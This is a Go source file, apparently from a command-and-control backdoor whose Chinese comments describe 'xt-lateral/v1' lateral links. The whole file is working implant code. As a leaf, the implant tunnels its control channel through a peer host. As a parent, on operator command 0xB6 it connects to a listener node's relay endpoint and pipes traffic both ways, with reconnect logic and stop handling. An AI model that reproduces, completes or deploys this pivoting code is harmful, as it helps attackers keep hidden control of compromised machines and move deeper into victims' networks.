package main

import (
	"context"
	"errors"
	"fmt"
	"io"
	"log"
	"net"
	"net/url"
	"strings"
	"sync"
	"time"

	"xuantong/tcpbeacon/internal/lateral"
	"xuantong/tcpproto"
)

// 横向链路（xt-lateral/v1）在后门侧有两副面孔：
//
//   - **叶子**（role=leaf）：与父级建立字节流，在流上完成 xt-lateral/v1 握手，
//     再把 XTLP/1 控制面原样跑在链路的 stream 0 上。控制面协议一个字都不用改，
//     只是「连接」从 TCP 变成了链路流。直连回落关闭：叶子没有直连路径。
//
//   - **父级**（role=parent）：收到 0xB6 后连上监听器节点的中继端点，在
//     「中继通道 ↔ 叶子传输」之间双向 copy 字节。父级是**笨管道**：不解析
//     xt-lateral 帧、不持有 link_key、不做流控决策——父级被拿下只暴露密文。
//
// 两侧共用 tcpproto 里的 0xB6 内容解析与中继握手行格式，保证「谁连谁、用哪把
// 密钥」只有一处定义。

const (
	// lateralDialTimeout 是横向传输建连的超时（秒）。
	lateralDialTimeout = 10 * time.Second
	// relayHandshakeTimeout 是中继端点握手的超时（秒）。
	//
	// 握手是同步做的：节点的拒绝（链路不存在 / 已撤销 / 父级不符）要立刻回报
	// 给操作员，拖到后台重试里就只剩日志了。
	relayHandshakeTimeout = 15 * time.Second
	// relayLeafDialTimeout 是父级拨叶子地址的超时（秒）。
	relayLeafDialTimeout = 10 * time.Second
)

// lateralLeafCaps 返回叶子在 xt-lateral/v1 握手里声明的能力。
//
// 能力 token 决定对端是否发对应的帧：叶子至少要声明 lateral_leaf_v1 与传输
// 能力（lateral_tcp_v1 / lateral_smb_v1）。
func lateralLeafCaps(lc lateralConfig) []string {
	caps := []string{"lateral_leaf_v1"}
	if lc.Transport == lateral.TransportSMB {
		caps = append(caps, "lateral_smb_v1")
	} else {
		caps = append(caps, "lateral_tcp_v1")
	}
	return caps
}

// lateralLeafConn 建立叶子侧的字节流并完成 xt-lateral/v1 握手。
//
// 返回的 net.Conn 是链路的 stream 0——控制面（XTLP/1）原样跑在它上面。
// cleanup 负责关掉**整条链路**（不只是这一条流）：只关流会让链路停在半开状态，
// 对端要等到空闲超时才发现。
func (b *beacon) lateralLeafConn(ctx context.Context) (net.Conn, func(), error) {
	lc := b.cfg.Lateral
	cfg := lateral.Config{
		LinkID:    lc.LinkID,
		LinkKey:   lc.LinkKey,
		Transport: lc.Transport,
		Direction: lc.Direction,
		Address:   lc.Address,
		BeaconID:  b.host.BeaconID,
		Features:  lateralLeafCaps(lc),
	}
	cfg = cfg.WithDefaults()
	if err := cfg.Validate(); err != nil {
		return nil, nil, err
	}
	raw, err := b.lateralTransport(ctx, lc)
	if err != nil {
		return nil, nil, err
	}
	link, err := lateral.NewClient(raw, cfg)
	if err != nil {
		_ = raw.Close()
		return nil, nil, fmt.Errorf("横向链路握手失败：%w", err)
	}
	stream, err := link.OpenStream(lateral.PurposeControl, "")
	if err != nil {
		_ = link.Close()
		return nil, nil, fmt.Errorf("打开链路控制流失败：%w", err)
	}
	log.Printf("横向链路已建立（link_id=%s，%s/%s）", lc.LinkID, lc.Transport, lc.Direction)
	return stream, func() { _ = link.Close() }, nil
}

// lateralTransport 按方向建立叶子侧的字节流。
//
//   - bind：叶子监听，等父级拨入（父级从 0xB6 里拿到叶子的地址）。
//   - reverse：叶子拨父级（父级监听，地址由父级在 0xB6 里给出）。
func (b *beacon) lateralTransport(ctx context.Context, lc lateralConfig) (net.Conn, error) {
	if lc.Transport != lateral.TransportTCP {
		return nil, fmt.Errorf("本后门只实现 TCP 横向传输，%s 未实现", lc.Transport)
	}
	switch lc.Direction {
	case lateral.DirectionBind:
		return listenForParent(ctx, lc.Address)
	case lateral.DirectionReverse:
		d := net.Dialer{Timeout: lateralDialTimeout}
		conn, err := d.DialContext(ctx, "tcp", lc.Address)
		if err != nil {
			return nil, fmt.Errorf("拨父级 %s 失败：%w", lc.Address, err)
		}
		return conn, nil
	default:
		return nil, fmt.Errorf("横向方向非法：%q", lc.Direction)
	}
}

// listenForParent 监听叶子地址并等待父级拨入。
//
// 等待期间不设读超时：父级可能过一会儿才上线（它要先连中继端点），提前超时
// 会让叶子反复重建监听。ctx 取消时关掉监听器，Accept 立刻返回。
func listenForParent(ctx context.Context, addr string) (net.Conn, error) {
	ln, err := net.Listen("tcp", addr)
	if err != nil {
		return nil, fmt.Errorf("监听横向地址 %s 失败：%w", addr, err)
	}
	// 监听器必须在这里关掉：只 accept 一条连接后就不再监听，但**不能**让套接字
	// 一直占着端口——重连时重新 bind 会撞上「address already in use」。
	defer ln.Close()
	stopped := make(chan struct{})
	defer close(stopped)
	go func() {
		select {
		case <-ctx.Done():
			_ = ln.Close()
		case <-stopped:
		}
	}()
	conn, err := ln.Accept()
	if err != nil {
		return nil, fmt.Errorf("等待父级接入失败：%w", err)
	}
	log.Printf("横向叶子已接入父级（%s）", conn.RemoteAddr())
	return conn, nil
}

// relayTarget 是中继端点地址的解析结果。
type relayTarget struct {
	// scheme 是 tcp / ws / wss。
	scheme string
	// host 是 host:port。
	host string
	// route 是端点的随机路径。
	route string
}

// parseRelayURL 解析 0xB6 第 3 段的中继地址。
//
// 本后门只实现 tcp 形态的中继通道（节点侧是 XTLP/1 over TCP，没有 HTTP 服务面）；
// ws / wss 形态解析得出来但会明确拒绝，不静默改走别的通道。
func parseRelayURL(raw string) (relayTarget, error) {
	raw = strings.TrimSpace(raw)
	if raw == "" {
		return relayTarget{}, errors.New("中继地址为空")
	}
	u, err := url.Parse(raw)
	if err != nil {
		return relayTarget{}, fmt.Errorf("中继地址非法：%w", err)
	}
	switch u.Scheme {
	case "tcp", "ws", "wss":
	default:
		return relayTarget{}, fmt.Errorf("中继地址的协议非法：%q", u.Scheme)
	}
	if u.Host == "" {
		return relayTarget{}, errors.New("中继地址缺少主机部分")
	}
	route := strings.TrimPrefix(u.Path, "/")
	if route == "" {
		return relayTarget{}, errors.New("中继地址缺少路径")
	}
	return relayTarget{scheme: u.Scheme, host: u.Host, route: route}, nil
}

// relayRefused 表示中继端点**明确拒绝**（链路不存在 / 已撤销 / 父级不符）。
//
// 与「网络不可达」分开：前者重试没有意义（重试到超时也只是白等），后者要重试。
type relayRefused struct {
	code   int
	reason string
}

func (e *relayRefused) Error() string {
	if e.reason == "" {
		return fmt.Sprintf("中继端点拒绝接入（code=%d）", e.code)
	}
	return fmt.Sprintf("中继端点拒绝接入（code=%d）：%s", e.code, e.reason)
}

// relayHandle 是一条运行中的中继。
type relayHandle struct {
	linkID string
	cancel context.CancelFunc

	mu sync.Mutex
	// closeConns 关闭当前中继会话的两条连接。
	//
	// 字节泵阻塞在 io.Copy 上，取消 ctx 不会让它停下来——不主动关连接，
	// 0xB7 回报「已停止」之后中继其实还在搬字节，同一 link_id 再来一次 0xB6
	// 就会跑出两条并行的中继。
	closeConns func()
}

// setCloser 登记本次会话的连接关闭函数。
func (h *relayHandle) setCloser(fn func()) {
	h.mu.Lock()
	h.closeConns = fn
	h.mu.Unlock()
}

// closeCurrent 关闭当前会话的连接（可重复调用）。
func (h *relayHandle) closeCurrent() {
	h.mu.Lock()
	fn := h.closeConns
	h.closeConns = nil
	h.mu.Unlock()
	if fn != nil {
		fn()
	}
}

// relayManager 管理本后门作为父级时建立的中继。
//
// 同 link_id 只跑一条中继（重复 0xB6 回报「链路任务已在运行」），0xB7 停止。
type relayManager struct {
	mu     sync.Mutex
	relays map[string]*relayHandle
}

// newRelayManager 构造中继管理器。
func newRelayManager() *relayManager {
	return &relayManager{relays: make(map[string]*relayHandle)}
}

// start 建立一条中继。
//
// 中继端点的握手是同步做的：节点的拒绝立刻回报给操作员。端点网络不可达时
// 转后台重试，不把任务挂在那里。
func (m *relayManager) start(r tcpproto.Relay, edgeID string) (string, error) {
	m.mu.Lock()
	if _, ok := m.relays[r.LinkID]; ok {
		m.mu.Unlock()
		return "", errors.New("链路任务已在运行")
	}
	m.mu.Unlock()

	target, err := parseRelayURL(r.RelayURL)
	if err != nil {
		return "", err
	}
	if target.scheme != "tcp" {
		return "", fmt.Errorf("不支持该功能：本后门未实现 %s 形态的中继通道", target.scheme)
	}

	ctx, cancel := context.WithCancel(context.Background())
	conn, err := dialRelayEndpoint(ctx, target, r, edgeID)
	if err != nil {
		var refused *relayRefused
		if errors.As(err, &refused) {
			// 端点明确拒绝：重试没有意义，直接回报。
			cancel()
			return "", err
		}
		// 网络类失败：登记后交给后台重试。
		h := m.register(r.LinkID, cancel)
		go m.run(ctx, h, r, edgeID, target, nil)
		return fmt.Sprintf("中继端点暂不可达（%v），已转入后台重试", err), nil
	}
	h := m.register(r.LinkID, cancel)
	go m.run(ctx, h, r, edgeID, target, conn)
	return fmt.Sprintf("链路中继已启动（link_id=%s）", r.LinkID), nil
}

// register 登记一条中继（同 link_id 覆盖旧的）。
func (m *relayManager) register(linkID string, cancel context.CancelFunc) *relayHandle {
	h := &relayHandle{linkID: linkID, cancel: cancel}
	m.mu.Lock()
	m.relays[linkID] = h
	m.mu.Unlock()
	return h
}

// stop 停止一条中继；返回它是否本来就在跑。
func (m *relayManager) stop(linkID string) bool {
	m.mu.Lock()
	h, ok := m.relays[linkID]
	delete(m.relays, linkID)
	m.mu.Unlock()
	if !ok {
		return false
	}
	h.cancel()
	// 主动关连接：字节泵阻塞在 io.Copy 上，只取消 ctx 停不下来。
	h.closeCurrent()
	return true
}

// stopAll 停止全部中继（进程退出时用）。
func (m *relayManager) stopAll() {
	m.mu.Lock()
	handles := make([]*relayHandle, 0, len(m.relays))
	for _, h := range m.relays {
		handles = append(handles, h)
	}
	m.relays = make(map[string]*relayHandle)
	m.mu.Unlock()
	for _, h := range handles {
		h.cancel()
		h.closeCurrent()
	}
}

// run 是中继的后台循环：建立叶子传输 → 搬运字节 → 断了按重试间隔重连。
//
// 连接时限（0xB6 第 9 段）到期即放弃：一直重试下去会让一条早就作废的链路
// 永远占着一个 socket。
func (m *relayManager) run(ctx context.Context, h *relayHandle, r tcpproto.Relay, edgeID string, target relayTarget, conn net.Conn) {
	defer m.unregister(r.LinkID)
	deadline := time.Now().Add(time.Duration(r.ConnectTimeout) * time.Second)
	for {
		if ctx.Err() != nil {
			return
		}
		err := m.pump(ctx, h, r, edgeID, target, conn)
		conn = nil
		if ctx.Err() != nil {
			return
		}
		if err == nil {
			log.Printf("链路 %s 中继已结束", r.LinkID)
			return
		}
		// 端点明确拒绝（链路已撤销 / 父级不符）：重试没有意义。
		var refused *relayRefused
		if errors.As(err, &refused) {
			log.Printf("链路 %s 中继被拒绝，停止重试：%v", r.LinkID, err)
			return
		}
		if time.Now().After(deadline) {
			log.Printf("链路 %s 中继超过连接时限（%d 秒），停止：%v", r.LinkID, r.ConnectTimeout, err)
			return
		}
		log.Printf("链路 %s 中继中断（%v），%d 秒后重连", r.LinkID, err, r.RetryInterval)
		select {
		case <-ctx.Done():
			return
		case <-time.After(time.Duration(r.RetryInterval) * time.Second):
		}
	}
}

// unregister 注销一条中继。
func (m *relayManager) unregister(linkID string) {
	m.mu.Lock()
	delete(m.relays, linkID)
	m.mu.Unlock()
}

// pump 建立一次完整的中继会话：中继通道 ↔ 叶子传输，双向搬运字节。
//
// conn 非 nil 表示中继通道已经握过手（首次尝试），nil 表示要重新连。
func (m *relayManager) pump(ctx context.Context, h *relayHandle, r tcpproto.Relay, edgeID string, target relayTarget, conn net.Conn) error {
	if conn == nil {
		c, err := dialRelayEndpoint(ctx, target, r, edgeID)
		if err != nil {
			return err
		}
		conn = c
	}
	defer conn.Close()

	leaf, err := dialLeaf(ctx, r)
	if err != nil {
		return err
	}
	defer leaf.Close()

	// 登记关闭函数：0xB7 要靠它把字节泵停下来。
	var once sync.Once
	h.setCloser(func() {
		once.Do(func() {
			_ = conn.Close()
			_ = leaf.Close()
		})
	})
	defer h.setCloser(nil)

	return pumpBytes(conn, leaf)
}

// dialRelayEndpoint 连上监听器节点的中继端点并完成握手。
//
// 握手行带 link_id、edge_id、随机路由与 per-link 凭据；节点校验不通过时会回
// 一个错误行（relayRefused），那类错误重试无意义。
func dialRelayEndpoint(ctx context.Context, target relayTarget, r tcpproto.Relay, edgeID string) (net.Conn, error) {
	d := net.Dialer{Timeout: relayHandshakeTimeout}
	conn, err := d.DialContext(ctx, "tcp", target.host)
	if err != nil {
		return nil, fmt.Errorf("连接中继端点 %s 失败：%w", target.host, err)
	}
	if err := conn.SetDeadline(time.Now().Add(relayHandshakeTimeout)); err != nil {
		_ = conn.Close()
		return nil, err
	}
	hello, err := tcpproto.BuildRelayHello(r.LinkID, edgeID, target.route, r.RelayKey)
	if err != nil {
		_ = conn.Close()
		return nil, err
	}
	if _, err := io.WriteString(conn, hello); err != nil {
		_ = conn.Close()
		return nil, fmt.Errorf("发送中继握手失败：%w", err)
	}
	reply, err := readLine(conn)
	if err != nil {
		_ = conn.Close()
		return nil, fmt.Errorf("读取中继应答失败：%w", err)
	}
	ready, code, reason, err := tcpproto.ParseRelayReply(reply)
	if err != nil {
		_ = conn.Close()
		return nil, fmt.Errorf("中继应答非法：%w", err)
	}
	if !ready {
		_ = conn.Close()
		return nil, &relayRefused{code: code, reason: reason}
	}
	// 握手后清掉 deadline：中继通道此后的存活由链路的 PING/PONG 与任务时限管。
	_ = conn.SetDeadline(time.Time{})
	return conn, nil
}

// dialLeaf 建立父级与叶子之间的字节流。
//
//   - bind：父级拨叶子的地址（叶子在监听）。
//   - reverse：父级在 parent_addr 上监听，等叶子拨入。
func dialLeaf(ctx context.Context, r tcpproto.Relay) (net.Conn, error) {
	switch r.Direction {
	case tcpproto.RelayDirectionBind:
		d := net.Dialer{Timeout: relayLeafDialTimeout}
		conn, err := d.DialContext(ctx, "tcp", r.ParentAddr)
		if err != nil {
			return nil, fmt.Errorf("拨叶子 %s 失败：%w", r.ParentAddr, err)
		}
		return conn, nil
	case tcpproto.RelayDirectionReverse:
		ln, err := net.Listen("tcp", r.ParentAddr)
		if err != nil {
			return nil, fmt.Errorf("监听父级地址 %s 失败：%w", r.ParentAddr, err)
		}
		defer ln.Close()
		stopped := make(chan struct{})
		defer close(stopped)
		go func() {
			select {
			case <-ctx.Done():
				_ = ln.Close()
			case <-stopped:
			}
		}()
		conn, err := ln.Accept()
		if err != nil {
			return nil, fmt.Errorf("等待叶子接入失败：%w", err)
		}
		return conn, nil
	default:
		return nil, fmt.Errorf("横向方向非法：%q", r.Direction)
	}
}

// pumpBytes 在中继通道与叶子传输之间双向搬运字节。
//
// 父级只做字节 copy：不解析 xt-lateral 帧、不解密、不持有 link_key。
// 任一侧结束就同时关掉两侧，并返回错误让上层决定是否重连——网络抖动导致的
// 断开必须重连，否则一次瞬时故障就让整条链路永久失效。
func pumpBytes(relayConn, leafConn net.Conn) error {
	done := make(chan struct{}, 2)
	go func() {
		_, _ = io.Copy(leafConn, relayConn)
		done <- struct{}{}
	}()
	go func() {
		_, _ = io.Copy(relayConn, leafConn)
		done <- struct{}{}
	}()
	<-done
	_ = relayConn.Close()
	_ = leafConn.Close()
	<-done
	return io.EOF
}

// readLine 读一行（以 \n 结束），上限 512 字节。
//
// 中继握手是一行短文本，超长说明对端不是我们要的东西：直接断开，不给它继续
// 说话的机会。
func readLine(conn net.Conn) (string, error) {
	buf := make([]byte, 0, 128)
	one := make([]byte, 1)
	for len(buf) < 512 {
		n, err := conn.Read(one)
		if n == 1 {
			if one[0] == '\n' {
				return string(buf), nil
			}
			buf = append(buf, one[0])
		}
		if err != nil {
			return "", err
		}
	}
	return "", errors.New("中继应答过长")
}
